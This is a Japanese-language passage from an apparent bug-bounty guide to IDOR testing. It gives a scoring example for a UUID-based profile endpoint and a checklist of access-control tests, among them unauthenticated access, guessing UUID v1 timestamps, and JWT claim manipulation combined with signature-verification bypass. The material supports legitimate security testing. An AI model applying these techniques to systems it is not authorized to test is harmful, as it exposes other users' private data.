└─ 優先度: 最高 (即テスト)

例2: 社内ツールの UUID v4 ユーザープロフィール
├─ ID形式: uuid_v4 → confidence_base = 0.25
├─ エンドポイント: content (プロフィール) → multiplier = 1.00
├─ 認証: bearer_token → adjustment = 0.00
├─ メソッド: GET → adjustment = 0.00
├─ 最終 confidence = 0.25
├─ データ機密性: confidential
├─ 影響範囲: single_user
├─ severity = medium
├─ bounty_estimate (tier3) = $200 - $1,000
└─ 優先度: 低 (他のIDOR候補を先にテスト)
```

---

## 7. IDOR テストのチェックリスト

```
□ 全てのAPIエンドポイントでID パラメータを列挙した
□ 各ID の形式を分類し、confidence を算出した
□ 水平IDOR: 同権限の別アカウントでテストした
□ 垂直IDOR: 低権限アカウントで高権限リソースにテストした
□ 未認証IDOR: 認証なしでテストした
□ 全HTTPメソッド (GET/POST/PUT/PATCH/DELETE) でテストした
□ ネストされたリソースの各IDレベルでテストした
□ GraphQL の node/nodes クエリでテストした
□ WebSocket メッセージ内のIDでテストした
□ ファイルダウンロード/エクスポートのIDでテストした
□ レスポンスからの ID 漏洩を収集・活用した
□ Base64/HashID のデコード・逆算を試みた
□ UUID v1 のタイムスタンプ推測を試みた
□ HTTPヘッダー内のID操作をテストした
□ JWT クレーム内のID操作をテストした (署名検証バイパスと組み合わせ)
□ バッチ操作/一括処理のIDでテストした
□ 証拠をスクリーンショット + HTTP リクエスト/レスポンスで保存した
```
